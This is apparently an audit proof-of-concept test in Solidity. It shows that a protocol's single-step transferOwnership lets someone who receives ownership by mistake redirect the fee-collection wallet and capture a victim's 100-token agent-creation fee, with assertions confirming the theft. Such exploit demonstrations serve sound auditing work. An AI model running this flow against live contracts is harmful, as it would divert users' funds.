// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9108_L10b2_r4 is ExhibitHarness {
    address constant LEGIT_FEE = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant ATTACKER = address(0xA77AC4E5);
    address constant VICTIM = address(0xB0B);

    function _setup() private {
        // Ordinary, documented owner configuration only.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(LEGIT_FEE);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("fee_redirected", 100e18);

        _victim(VICTIM);
        _victim(LEGIT_FEE);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setup();

        // Owner uses the documented transferOwnership (single-step, no acceptance,
        // no cancellation) and sends it to the attacker's fresh wallet by mistake.
        blueprint.transferOwnership(ATTACKER);

        // Attacker, now owner, redirects fee collection to self.
        vm.prank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);

        // Ordinary user creates an agent; the fee flows to the attacker.
        bytes32 pid = keccak256("proj");
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not capture fee");
        assertEq(mockToken.balanceOf(LEGIT_FEE), 0, "legit fee wallet should have been drained");
    }
}
